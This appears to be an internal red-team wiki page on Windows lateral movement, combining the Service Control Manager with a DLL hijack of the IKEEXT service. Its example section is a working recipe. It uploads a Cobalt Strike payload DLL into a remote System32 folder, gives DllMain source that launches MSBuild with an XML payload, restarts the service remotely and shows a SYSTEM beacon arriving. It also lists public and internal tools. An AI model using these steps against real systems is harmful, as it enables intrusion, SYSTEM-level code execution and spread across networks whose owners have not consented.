# Service Control Manager (SCM)

- [Overview](#ServiceControlManager(SCM)-Overview)
- [Hijackable Services](#ServiceControlManager(SCM)-HijackableServices)
- [Example](#ServiceControlManager(SCM)-Example)
- [Tools](#ServiceControlManager(SCM)-Tools)
  - [Public Tools](#ServiceControlManager(SCM)-PublicTools)
  - [Internal Tools](#ServiceControlManager(SCM)-InternalTools)
- [References](#ServiceControlManager(SCM)-References)

# Overview

The Service Control Manager (SCM) is a RPC server started at boot to allow remote machines to configure/control services running on a system. SCM can be interacted with remotely via either DCERPC or [WMI](/pages/viewpage.action?pageId=43614332). When combined with [DLL hijacks](/display/STA/DLL+Hijacking) in default Windows services, SCM can be useful as a [lateral movement](/display/STA/Lateral+Movement) technique. A DLL is placed onto the target host and services known to attempt to load non-existent DLLs restarted remotely using SCM, to cause the malicious DLL to be loaded. At least two default services (IKEEXT and SessionEnv) will attempt to load non-existent DLLs when started.

# Hijackable Services

See [DLL Hijacks - Windows Services](/display/STA/DLL+Hijacks+-+Windows+Services).

# Example

Query IKEEXT status:

```
shell sc \\HOST1234 query IKEEXT


SERVICE_NAME: IKEEXT 
        TYPE               : 30  WIN32  
        STATE              : 1  STOPPED 
        WIN32_EXIT_CODE    : 0  (0x0)
        SERVICE_EXIT_CODE  : 0  (0x0)
        CHECKPOINT         : 0x0
        WAIT_HINT          : 0x0
```

```

```

Upload DLL to right location:

```
cd \\HOST1234\C$\Windows\System32


upload /opt/cobaltstrike/payloads/CAYMAN/wlbsctrl.dll
```

```

```

Example DLL content:

```
#include "pch.h"


BOOL APIENTRY DllMain( HMODULE hModule,
                       DWORD  ul_reason_for_call,
                       LPVOID lpReserved
                     )
{
    switch (ul_reason_for_call)
    {
    case DLL_PROCESS_ATTACH:
                WinExec("C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\Msbuild.exe C:\\temp\\sccm_x64.xml /noconsolelogger", 0);
                break;
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```

Start the IKEEXT service:

```
shell sc \\HOST1234 start IKEEXT


SERVICE_NAME: IKEEXT 
        TYPE               : 30  WIN32  
        STATE              : 2  START_PENDING 
                                (NOT_STOPPABLE, NOT_PAUSABLE, IGNORES_SHUTDOWN)
        WIN32_EXIT_CODE    : 0  (0x0)
        SERVICE_EXIT_CODE  : 0  (0x0)
        CHECKPOINT         : 0x0
        WAIT_HINT          : 0x7d0
        PID                : 4568
        FLAGS              :
```

```

```

Get a shell:

```
*** initial beacon from SYSTEM *@10.30.10.147 (HOST1234)
```

# Tools

## Public Tools

- [SCShell](https://github.com/SpiderLabs/SCShell) (DCERPC) (Python)
- [SharpMove](https://github.com/0xthirteen/SharpMove) (DCERPC & WMI) (.NET)

## Internal Tools

- [PENGUIN SLIDE](https://bitbucket.cybercx.com.au/projects/STATOOLS/repos/cosmic-aviary/browse/PENGUINSLIDE) (WMI) (.NET)

# References

- [SpectreOps - Lateral Movement — SCM and DLL Hijacking Primer](https://posts.specterops.io/lateral-movement-scm-and-dll-hijacking-primer-d2f61e8ab992)
- [Trustwave Spider Labs - SCshell: Fileless Lateral Movement Using Service Manager](https://www.trustwave.com/en-us/resources/blogs/spiderlabs-blog/scshell-fileless-lateral-movement-using-service-manager/)